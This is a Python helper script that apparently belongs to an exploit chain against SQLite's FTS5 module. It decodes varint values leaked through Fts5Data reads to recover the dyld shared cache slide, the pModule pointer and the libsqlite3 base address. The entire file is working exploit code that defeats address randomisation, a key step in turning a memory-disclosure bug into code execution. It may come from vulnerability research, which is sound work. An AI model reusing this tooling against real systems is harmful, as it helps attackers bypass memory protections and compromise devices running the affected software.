#!/usr/bin/env python3
"""Decode observed Fts5Data-read deltas into candidate dsc slides.

Model (static): Fts5FullTable.base.pModule = P = P0 + slide, P0 = 0x1e41548f8,
slide = s*0x4000, 0 <= s < 0xC000 (slide < 0x30000000).
A read at offset K returns delta = varint value at P[K:].
Candidate slides are filtered by canonical varint bytes == candidate bytes.
Prints candidate set; if >1, a verification read is needed (see RAPPORT).
"""
import sys
P0 = 0x1E41548F8
ALL = [s * 0x4000 for s in range(0, 0xC000)]
def enc(v):
    out = []
    while True:
        out.append(v & 0x7f); v >>= 7
        if v == 0: break
    out.reverse()
    return bytes([x | 0x80 for x in out[:-1]] + [out[-1]])
def decode(reads):
    cands = set(ALL); used = []
    for k in sorted(reads, key=lambda x: [1, 0, 2, 3, 4].index(x) if x in [1, 0, 2, 3, 4] else 9):
        v = enc(reads[k])
        nc = {c for c in cands if (P0 + c).to_bytes(8, 'little')[k:k + len(v)] == v}
        if nc:
            cands = nc; used.append(k)
            if len(cands) == 1: break
    return cands, used
if __name__ == "__main__":
    reads = {}
    for a in sys.argv[1:]:
        k, v = a.split("=")
        reads[int(k)] = int(v, 0)
    cands, used = decode(reads)
    print("used K:", used, "candidates:", len(cands))
    for c in sorted(cands)[:8]:
        P = P0 + c
        print("  slide=0x%08X pModule=0x%X base_libsqlite3=0x%X" % (c, P, P - 0x459C48F8))
    if len(cands) == 1:
        c = list(cands)[0]; P = P0 + c
        print("UNIQUE slide=0x%08X pModule=0x%X base=0x%X" % (c, P, P - 0x459C48F8))
